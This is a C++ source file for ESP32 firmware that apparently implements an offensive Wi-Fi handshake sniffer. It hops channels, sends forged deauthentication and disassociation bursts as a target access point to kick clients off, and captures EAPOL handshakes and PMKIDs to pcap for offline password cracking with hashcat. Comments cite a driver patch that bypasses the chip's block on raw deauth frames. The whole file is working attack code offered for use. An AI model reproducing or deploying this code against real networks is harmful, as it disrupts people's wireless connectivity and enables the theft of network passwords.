#include "HandshakeSniffer.h"
#include <WiFi.h>
#include <esp_wifi.h>
#include <stdarg.h>
#include <stdio.h>
#include <string.h>
#include "../../NetManager.h"
#include "../wifi_atk/RawTx.h"
#include "Log.h"

namespace {
constexpr uint32_t CHANNEL_HOLD_MS = 300;      // RECON dwell per channel
constexpr uint32_t DEAUTH_BURST_GAP_MS = 150;  // hopping: gap between bursts
constexpr uint32_t DEAUTH_BURST_GAP_LOCKED_MS = 50;  // locked: denser kick
constexpr uint32_t DEAUTH_COOLDOWN_MS = 4000;  // hopping only: don't re-pick same AP immediately
// Clients often take several seconds to notice the kick and reauth; 2.5s
// was too short and caused WAIT timeouts before M1/M2 arrived.
constexpr uint32_t WAIT_WINDOW_MS = 10000;
// Large enough for M3 with GTK in Key Data; frames above this are dropped.
constexpr size_t MAX_FRAME_LEN = 512;
constexpr size_t RING_SIZE = 24;

constexpr uint8_t LLC_EAPOL_SIG[8] = {0xAA, 0xAA, 0x03, 0x00,
                                       0x00, 0x00, 0x88, 0x8E};

enum EapolMsg { EAPOL_UNKNOWN = -1, EAPOL_M1 = 0, EAPOL_M2, EAPOL_M3, EAPOL_M4 };

struct RingEntry {
  uint8_t data[MAX_FRAME_LEN];
  uint16_t len;
  uint8_t channel;
  int8_t rssi;
  bool isEapol;       // false => beacon/probe-response
  bool isRealBeacon;  // subtype 0x08 (vs probe-resp 0x05); ignored for EAPOL
};

RingEntry g_ring[RING_SIZE];
// Single-producer (promiscuous callback, on the WiFi driver task) / single-
// consumer (tick(), on the UI task) ring. Both indices always stay within
// [0, RING_SIZE); capacity is RING_SIZE-1 usable slots so head==tail is
// unambiguously "empty" -- same tolerant, lock-free style as
// WifiChannelScanner's g_scanDone and PacketPulsePage's frame counters.
volatile uint32_t g_ringHead = 0;
volatile uint32_t g_ringTail = 0;

// Only one HandshakeSniffer is ever active (page-owned lifecycle, same
// single-radio assumption as WifiChannelScanner), so the promiscuous
// callback -- which must be a bare function pointer -- reaches it through
// this pointer instead of a capturing closure.
HandshakeSniffer *g_active = nullptr;

// Header length up to (but not including) the LLC/SNAP payload, accounting
// for WDS (ToDS&&FromDS), QoS, and HT Control (Order bit on QoS frames).
int dataHeaderLen(const uint8_t *fc) {
  bool toDs = fc[1] & 0x01;
  bool fromDs = fc[1] & 0x02;
  bool order = fc[1] & 0x80;
  uint8_t subtype = (fc[0] >> 4) & 0x0F;
  bool qos = subtype & 0x08;
  int len = 24;  // FC(2)+Duration(2)+Addr1(6)+Addr2(6)+Addr3(6)+SeqCtrl(2)
  if (toDs && fromDs) len += 6;
  if (qos) len += 2;
  if (qos && order) len += 4;  // HT Control
  return len;
}

bool payloadIsEapol(const uint8_t *payload, uint16_t len) {
  int hdrLen = dataHeaderLen(payload);
  if (len >= (size_t)hdrLen + sizeof(LLC_EAPOL_SIG) &&
      memcmp(payload + hdrLen, LLC_EAPOL_SIG, sizeof(LLC_EAPOL_SIG)) == 0) {
    return true;
  }
  // Fallbacks matching Bruce's isItEAPOL (plain 24B / QoS +2).
  if (len >= 32 &&
      memcmp(payload + 24, LLC_EAPOL_SIG, sizeof(LLC_EAPOL_SIG)) == 0) {
    return true;
  }
  if (len >= 34 &&
      memcmp(payload + 26, LLC_EAPOL_SIG, sizeof(LLC_EAPOL_SIG)) == 0) {
    return true;
  }
  return false;
}

// AP BSSID for an infrastructure data frame (Bruce-style).
const uint8_t *resolveApBssid(const uint8_t *fc) {
  const uint8_t *addr1 = fc + 4;
  const uint8_t *addr2 = fc + 10;
  const uint8_t *addr3 = fc + 16;
  if (memcmp(addr1, addr3, 6) == 0) return addr1;
  if (memcmp(addr2, addr3, 6) == 0) return addr2;
  bool toDs = fc[1] & 0x01;
  bool fromDs = fc[1] & 0x02;
  if (fromDs && !toDs) return addr2;  // AP -> STA
  if (toDs && !fromDs) return addr1;  // STA -> AP
  return addr3;
}

bool frameMentionsBssid(const uint8_t *fc, const uint8_t *bssid) {
  return memcmp(fc + 4, bssid, 6) == 0 || memcmp(fc + 10, bssid, 6) == 0 ||
         memcmp(fc + 16, bssid, 6) == 0;
}

EapolMsg classifyEapol(uint16_t keyInfo) {
  bool install = keyInfo & 0x0040;
  bool ack = keyInfo & 0x0080;
  bool mic = keyInfo & 0x0100;
  bool secure = keyInfo & 0x0200;
  if (ack && !mic) return EAPOL_M1;
  if (!ack && mic && !secure) return EAPOL_M2;
  if (ack && mic && install) return EAPOL_M3;
  if (!ack && mic && secure && !install) return EAPOL_M4;
  return EAPOL_UNKNOWN;
}

// True when EAPOL-Key M1 Key Data contains an RSN PMKID KDE (00-0F-AC type 4).
// Layout after LLC/SNAP: EAPOL hdr(4) + desc type(1) + key info(2) + key len(2)
// + replay(8) + nonce(32) + IV(16) + RSC(8) + MIC(16) + key-data-len(2) + data.
bool eapolM1HasPmkid(const uint8_t *eapol, size_t eapolLen, uint16_t keyInfo) {
  if (keyInfo & 0x1000) return false;  // Encrypted Key Data
  constexpr size_t kKeyDataLenOff = 4 + 1 + 2 + 2 + 8 + 32 + 16 + 8 + 16;
  if (eapolLen < kKeyDataLenOff + 2) return false;
  uint16_t kdLen = ((uint16_t)eapol[kKeyDataLenOff] << 8) | eapol[kKeyDataLenOff + 1];
  size_t kdOff = kKeyDataLenOff + 2;
  if (kdLen == 0 || kdOff + kdLen > eapolLen) return false;

  size_t pos = kdOff;
  size_t end = kdOff + kdLen;
  while (pos + 2 <= end) {
    uint8_t tag = eapol[pos];
    uint8_t tagLen = eapol[pos + 1];
    if (pos + 2 + tagLen > end) break;
    // Vendor-specific: OUI 00-0F-AC, type 0x04 (PMKID), then 16-byte PMKID.
    if (tag == 0xDD && tagLen >= 4 + 16 &&
        eapol[pos + 2] == 0x00 && eapol[pos + 3] == 0x0F &&
        eapol[pos + 4] == 0xAC && eapol[pos + 5] == 0x04) {
      return true;
    }
    pos += 2 + tagLen;
  }
  return false;
}

void onPromiscuousFrame(void *buf, wifi_promiscuous_pkt_type_t type) {
  auto *pkt = static_cast<const wifi_promiscuous_pkt_t *>(buf);
  const uint8_t *fc = pkt->payload;
  uint16_t len = pkt->rx_ctrl.sig_len;
  if (len < 24 || len > MAX_FRAME_LEN) return;

  uint8_t frameType = (fc[0] >> 2) & 0x03;
  uint8_t subtype = (fc[0] >> 4) & 0x0F;

  bool wantBeacon = (type == WIFI_PKT_MGMT || frameType == 0) &&
                    (subtype == 0x08 || subtype == 0x05);  // beacon/probe-resp
  bool wantEapol =
      (type == WIFI_PKT_DATA || frameType == 2) && payloadIsEapol(fc, len);
  if (!wantBeacon && !wantEapol) return;

  // ESP32 includes the 4-byte FCS in sig_len for management frames; strip
  // it so SSID IE walks and cracker parsers see a clean 802.11 body.
  // Leave data/EAPOL alone -- LLC offsets must stay exact.
  uint16_t storeLen = len;
  if (wantBeacon && storeLen >= 4) storeLen -= 4;

  uint32_t next = (g_ringHead + 1) % RING_SIZE;
  if (next == g_ringTail) return;  // ring full; drop (tolerant, as above)
  RingEntry &e = g_ring[g_ringHead];
  memcpy(e.data, pkt->payload, storeLen);
  e.len = storeLen;
  e.channel = g_active ? g_active->currentChannel() : 0;
  e.rssi = pkt->rx_ctrl.rssi;
  e.isEapol = wantEapol;
  e.isRealBeacon = wantBeacon && subtype == 0x08;
  g_ringHead = next;
}

}  // namespace

void HandshakeSniffer::note(const char *fmt, ...) {
  char buf[96];
  va_list ap;
  va_start(ap, fmt);
  vsnprintf(buf, sizeof(buf), fmt, ap);
  va_end(ap);

  Log::info("HandshakeSniffer: %s", buf);

  if (statusCount_ == STATUS_LINES) {
    memmove(status_[0], status_[1], STATUS_LEN);
    statusCount_ = STATUS_LINES - 1;
  }
  strlcpy(status_[statusCount_], buf, STATUS_LEN);
  statusCount_++;
}

void HandshakeSniffer::clearTargets() {
  for (int i = 0; i < MAX_TARGETS; i++) {
    Target &t = targets_[i];
    t.store.reset();
    memset(t.bssid, 0, sizeof(t.bssid));
    memset(t.ssid, 0, sizeof(t.ssid));
    t.channel = 0;
    t.rssi = -127;
    t.lastSeenMs = 0;
    memset(t.beacon, 0, sizeof(t.beacon));
    t.beaconLen = 0;
    t.beaconIsReal = false;
    t.eapolSeenMask = 0;
    t.handshakeCaptured = false;
    t.loggedToStore = false;
    t.deauthsSent = 0;
    t.lastDeauthMs = 0;
  }
  targetCount_ = 0;
  activeTarget_ = -1;
}

void HandshakeSniffer::begin(PcapStore::Backend backend) {
  clearTargets();

  backend_ = backend;
  locked_ = false;
  deauthEnabled_ = true;
  memset(lockedBssid_, 0, sizeof(lockedBssid_));
  clearDeauthDest();
  phase_ = RECON;
  channel_ = MIN_CHANNEL;
  phaseStartMs_ = millis();
  lastHopMs_ = millis();
  handshakeCount_ = 0;
  framesSeen_ = 0;
  deauthsSentTotal_ = 0;
  g_ringHead = 0;
  g_ringTail = 0;
  statusCount_ = 0;
  memset(status_, 0, sizeof(status_));

  g_active = this;
  Net::parkRadio();
  {
    wifi_promiscuous_filter_t filt = {};
    filt.filter_mask =
        WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA;
    esp_wifi_set_promiscuous_filter(&filt);
  }
  esp_wifi_set_promiscuous_rx_cb(&onPromiscuousFrame);
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_channel(channel_, WIFI_SECOND_CHAN_NONE);
  note("started (%s) RECON CH%02d",
       backend == PcapStore::BACKEND_SD ? "SD" : "PSRAM", channel_);
}

void HandshakeSniffer::beginTargeted(PcapStore::Backend backend,
                                     const uint8_t *bssid, const char *ssid,
                                     uint8_t channel, int8_t rssi,
                                     const uint8_t *staMac) {
  clearTargets();

  backend_ = backend;
  locked_ = true;
  deauthEnabled_ = true;
  memcpy(lockedBssid_, bssid, 6);
  if (staMac) {
    setDeauthDest(staMac);
  } else {
    clearDeauthDest();
  }
  channel_ = channel < MIN_CHANNEL
                 ? MIN_CHANNEL
                 : (channel > MAX_CHANNEL ? MAX_CHANNEL : channel);
  phaseStartMs_ = millis();
  lastHopMs_ = millis();
  handshakeCount_ = 0;
  framesSeen_ = 0;
  deauthsSentTotal_ = 0;
  g_ringHead = 0;
  g_ringTail = 0;
  statusCount_ = 0;
  memset(status_, 0, sizeof(status_));

  Target &t = targets_[0];
  memcpy(t.bssid, bssid, 6);
  strlcpy(t.ssid, ssid && ssid[0] ? ssid : "hidden", sizeof(t.ssid));
  t.channel = channel_;
  t.rssi = rssi;
  t.lastSeenMs = millis();
  targetCount_ = 1;
  activeTarget_ = 0;
  phase_ = INTERACT;

  g_active = this;
  Net::parkRadio();
  {
    wifi_promiscuous_filter_t filt = {};
    filt.filter_mask =
        WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA;
    esp_wifi_set_promiscuous_filter(&filt);
  }
  esp_wifi_set_promiscuous_rx_cb(&onPromiscuousFrame);
  esp_wifi_set_promiscuous(true);
  esp_wifi_set_channel(channel_, WIFI_SECOND_CHAN_NONE);
  if (deauthDestSet_) {
    note("INTERACT '%s' CH%02d STA %02X:%02X:..", t.ssid, channel_,
         deauthDest_[0], deauthDest_[1]);
  } else {
    note("INTERACT '%s' CH%02d", t.ssid, channel_);
  }
}

void HandshakeSniffer::end() {
  esp_wifi_set_promiscuous(false);
  if (g_active == this) {
    g_active = nullptr;
    Net::unparkRadio();
  }
  locked_ = false;
  clearDeauthDest();
  // Close out any still-open SD handles; PSRAM buffers stay resident so
  // LootServer can serve them afterward (see PcapStore::finalize()).
  for (int i = 0; i < targetCount_; i++) targets_[i].store.finalize();
}

void HandshakeSniffer::releaseLoot() {
  for (int i = 0; i < MAX_TARGETS; i++) targets_[i].store.reset();
  targetCount_ = 0;
  activeTarget_ = -1;
  handshakeCount_ = 0;
}

void HandshakeSniffer::hop() {
  if (locked_) return;  // stay on the seeded channel
  if (millis() - lastHopMs_ < CHANNEL_HOLD_MS) return;
  lastHopMs_ = millis();
  channel_ = (channel_ >= MAX_CHANNEL) ? MIN_CHANNEL : channel_ + 1;
  esp_wifi_set_channel(channel_, WIFI_SECOND_CHAN_NONE);
}

void HandshakeSniffer::pickTarget() {
  if (!deauthEnabled_) return;
  const int cap = locked_ ? MAX_DEAUTHS_LOCKED : MAX_DEAUTHS_PER_TARGET;
  for (int i = 0; i < targetCount_; i++) {
    Target &t = targets_[i];
    if (locked_ && memcmp(t.bssid, lockedBssid_, 6) != 0) continue;
    if (t.handshakeCaptured) continue;
    if (t.channel != channel_) continue;
    if (t.deauthsSent >= cap) continue;
    // Hopping only: don't hammer the same AP the moment WAIT/RECON returns.
    // Locked mode already spent WAIT_WINDOW_MS listening; skip this.
    if (!locked_ && t.lastDeauthMs != 0 &&
        millis() - t.lastDeauthMs < DEAUTH_COOLDOWN_MS)
      continue;
    activeTarget_ = i;
    phase_ = INTERACT;
    phaseStartMs_ = millis();
    note("INTERACT '%s' CH%02d", t.ssid[0] ? t.ssid : "?", t.channel);
    return;
  }
}

void HandshakeSniffer::sendDeauth(Target &t) {
  // Bidirectional deauth + disassoc forged as the target AP -- forces
  // associated clients to reassociate. Unicast when deauthDestSet_, else
  // broadcast. Requires the WSL bypass (WslBypass.cpp + patch_net80211.py).
  if (!deauthEnabled_) return;
  if (t.channel >= MIN_CHANNEL && t.channel <= MAX_CHANNEL &&
      t.channel != channel_) {
    channel_ = t.channel;
    esp_wifi_set_channel(channel_, WIFI_SECOND_CHAN_NONE);
  }

  const uint8_t *dest = deauthDestSet_ ? deauthDest_ : nullptr;
  uint8_t broadcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
  if (!dest) dest = broadcast;

  // One successful burst = one step toward the per-target cap. TX display
  // counts actual frames (same units as DeauthFlood). Do not Serial-log
  // every burst: USB-CDC printf on the UI task stalls tick() and was why
  // locked-mode TX crawled.
  uint32_t sent = RawTx::txBidirectionalBurst(t.bssid, dest);
  deauthsSentTotal_ += sent;
  if (sent == 0) return;

  t.deauthsSent++;
  t.lastDeauthMs = millis();
}

void HandshakeSniffer::setDeauthDest(const uint8_t *staMac) {
  if (!staMac) {
    clearDeauthDest();
    return;
  }
  memcpy(deauthDest_, staMac, 6);
  deauthDestSet_ = true;
}

void HandshakeSniffer::clearDeauthDest() {
  memset(deauthDest_, 0xFF, 6);
  deauthDestSet_ = false;
}

void HandshakeSniffer::setDeauthEnabled(bool on) {
  if (deauthEnabled_ == on) return;
  deauthEnabled_ = on;
  if (!on && (phase_ == INTERACT || phase_ == WAIT)) {
    activeTarget_ = -1;
    phase_ = RECON;
  }
  if (on && locked_ && targetCount_ > 0 && !targets_[0].handshakeCaptured) {
    targets_[0].deauthsSent = 0;
    targets_[0].lastDeauthMs = 0;
    activeTarget_ = 0;
    phase_ = INTERACT;
    phaseStartMs_ = millis();
  }
  note(on ? "deauth ON" : "PASSIVE sniff");
}

void HandshakeSniffer::tick() {
  drainQueue();

  // Passive-flight safety: if deauth was toggled off mid-burst, stop TX.
  if (!deauthEnabled_ && (phase_ == INTERACT || phase_ == WAIT)) {
    activeTarget_ = -1;
    phase_ = RECON;
  }

  switch (phase_) {
    case RECON:
      hop();
      pickTarget();
      break;

    case INTERACT: {
      Target &t = targets_[activeTarget_];
      const int cap = locked_ ? MAX_DEAUTHS_LOCKED : MAX_DEAUTHS_PER_TARGET;
      if (t.deauthsSent >= cap) {
        phase_ = WAIT;
        phaseStartMs_ = millis();
        note("WAIT EAPOL '%s' %ds", t.ssid[0] ? t.ssid : "?",
             (int)(WAIT_WINDOW_MS / 1000));
        break;
      }
      const uint32_t gap =
          locked_ ? DEAUTH_BURST_GAP_LOCKED_MS : DEAUTH_BURST_GAP_MS;
      if (t.lastDeauthMs == 0 || millis() - t.lastDeauthMs >= gap) {
        sendDeauth(t);
      }
      break;
    }

    case WAIT: {
      Target &t = targets_[activeTarget_];
      if (t.handshakeCaptured || millis() - phaseStartMs_ > WAIT_WINDOW_MS) {
        if (!t.handshakeCaptured) {
          note("WAIT timeout '%s' m=0x%02X", t.ssid[0] ? t.ssid : "?",
               t.eapolSeenMask);
          // Locked (targeted) mode: reset the deauth cap and go straight
          // back to INTERACT. Hopping returns to RECON (cooldown applies).
          if (locked_) {
            t.deauthsSent = 0;
            t.lastDeauthMs = 0;
            phase_ = INTERACT;
            phaseStartMs_ = millis();
            break;
          }
        }
        activeTarget_ = -1;
        phase_ = RECON;
      }
      break;
    }
  }
}

void HandshakeSniffer::drainQueue() {
  while (g_ringTail != g_ringHead) {
    RingEntry &e = g_ring[g_ringTail];
    framesSeen_++;
    if (e.isEapol) {
      handleEapol(e.data, e.len, e.channel, e.rssi);
    } else {
      handleBeacon(e.data, e.len, e.channel, e.rssi, e.isRealBeacon);
    }
    g_ringTail = (g_ringTail + 1) % RING_SIZE;
  }
}

int HandshakeSniffer::findOrAddTarget(const uint8_t *bssid) {
  if (locked_ && memcmp(bssid, lockedBssid_, 6) != 0) return -1;
  for (int i = 0; i < targetCount_; i++) {
    if (memcmp(targets_[i].bssid, bssid, 6) == 0) return i;
  }
  if (targetCount_ >= MAX_TARGETS) return -1;
  int idx = targetCount_++;
  memcpy(targets_[idx].bssid, bssid, 6);
  return idx;
}

void HandshakeSniffer::handleBeacon(const uint8_t *buf, uint16_t len,
                                    uint8_t channel, int8_t rssi,
                                    bool isRealBeacon) {
  // Fixed header(24) + fixed params (timestamp8+interval2+capability2=12).
  if (len < 36) return;
  const uint8_t *bssid = buf + 10;  // Addr2 (transmitter == BSSID for beacons)

  char ssid[33] = {0};
  uint16_t pos = 36;
  while (pos + 2 <= len) {
    uint8_t tag = buf[pos];
    uint8_t tagLen = buf[pos + 1];
    if ((uint32_t)pos + 2 + tagLen > len) break;
    if (tag == 0) {  // SSID element
      uint8_t n = tagLen > 32 ? 32 : tagLen;
      memcpy(ssid, buf + pos + 2, n);
      ssid[n] = 0;
      break;
    }
    pos += 2 + tagLen;
  }

  int idx = findOrAddTarget(bssid);
  if (idx < 0) return;
  Target &t = targets_[idx];
  bool isNew = (t.lastSeenMs == 0);
  if (ssid[0]) strlcpy(t.ssid, ssid, sizeof(t.ssid));
  t.channel = channel;
  t.rssi = rssi;
  t.lastSeenMs = millis();

  // Prefer a real Beacon over Probe Response for the pcap lead-in frame.
  if (isRealBeacon || t.beaconLen == 0 || !t.beaconIsReal) {
    uint16_t n = len < sizeof(t.beacon) ? len : sizeof(t.beacon);
    memcpy(t.beacon, buf, n);
    t.beaconLen = n;
    t.beaconIsReal = isRealBeacon;
  }

  if (isNew) {
    note("AP '%s' CH%02d t=%d", t.ssid[0] ? t.ssid : "hidden", t.channel,
         targetCount_);
  }
}

void HandshakeSniffer::persistFrame(Target &t, const uint8_t *buf,
                                    uint16_t len) {
  if (len == 0 || backend_ == PcapStore::BACKEND_NONE) return;
  if (!t.store.isOpen()) {
    if (!t.store.beginFile(backend_, t.ssid, t.bssid)) return;
  }
  t.store.writeFrame(buf, len);
}

void HandshakeSniffer::handleEapol(const uint8_t *buf, uint16_t len,
                                   uint8_t channel, int8_t rssi) {
  // Locked mode: accept the frame if any address matches the target BSSID
  // (Addr3 alone is wrong for some ToDS/FromDS layouts).
  if (locked_ && !frameMentionsBssid(buf, lockedBssid_)) return;

  const uint8_t *bssid = locked_ ? lockedBssid_ : resolveApBssid(buf);
  int idx = findOrAddTarget(bssid);
  if (idx < 0) return;
  Target &t = targets_[idx];
  t.channel = channel;
  t.rssi = rssi;
  t.lastSeenMs = millis();

  int hdrLen = dataHeaderLen(buf);
  // If HT-aware header length misses the LLC, try Bruce's fixed offsets.
  const uint8_t *eapol = nullptr;
  size_t eapolLen = 0;
  if (len >= (size_t)hdrLen + sizeof(LLC_EAPOL_SIG) + 7 &&
      memcmp(buf + hdrLen, LLC_EAPOL_SIG, sizeof(LLC_EAPOL_SIG)) == 0) {
    eapol = buf + hdrLen + sizeof(LLC_EAPOL_SIG);
    eapolLen = len - hdrLen - sizeof(LLC_EAPOL_SIG);
  } else if (len >= 32 + 7 &&
             memcmp(buf + 24, LLC_EAPOL_SIG, sizeof(LLC_EAPOL_SIG)) == 0) {
    eapol = buf + 24 + sizeof(LLC_EAPOL_SIG);
    eapolLen = len - 24 - sizeof(LLC_EAPOL_SIG);
  } else if (len >= 34 + 7 &&
             memcmp(buf + 26, LLC_EAPOL_SIG, sizeof(LLC_EAPOL_SIG)) == 0) {
    eapol = buf + 26 + sizeof(LLC_EAPOL_SIG);
    eapolLen = len - 26 - sizeof(LLC_EAPOL_SIG);
  } else {
    return;
  }

  uint16_t keyInfo = ((uint16_t)eapol[5] << 8) | eapol[6];
  EapolMsg msg = classifyEapol(keyInfo);
  if (msg == EAPOL_UNKNOWN) return;

  uint8_t bit = 1 << (uint8_t)msg;
  if (t.eapolSeenMask & bit) return;  // already have this message
  t.eapolSeenMask |= bit;

  static const char *kMsgName[] = {"M1", "M2", "M3", "M4"};
  note("EAPOL %s '%s' m=0x%02X", kMsgName[(int)msg],
       t.ssid[0] ? t.ssid : "?", t.eapolSeenMask);

  if (!t.loggedToStore && t.beaconLen > 0) {
    persistFrame(t, t.beacon, t.beaconLen);
    t.loggedToStore = true;
  }
  persistFrame(t, buf, len);

  // PMKID in M1 Key Data is enough for offline crack (hashcat 16800) without
  // waiting for a client MIC message.
  bool gotPmkid =
      msg == EAPOL_M1 && eapolM1HasPmkid(eapol, eapolLen, keyInfo);

  // Any adjacent EAPOL pair (M1+M2 or M2+M3) is the conventional minimum
  // needed to crack offline -- heuristic, not a strict protocol validation.
  bool hadPair = (t.eapolSeenMask & 0x03) == 0x03 ||
                 (t.eapolSeenMask & 0x06) == 0x06;

  if ((gotPmkid || hadPair) && !t.handshakeCaptured) {
    t.handshakeCaptured = true;
    handshakeCount_++;
    note("%s '%s' %uB", gotPmkid && !hadPair ? "PMKID OK" : "HS OK",
         t.ssid[0] ? t.ssid : "?", (unsigned)t.store.byteCount());
  }
}
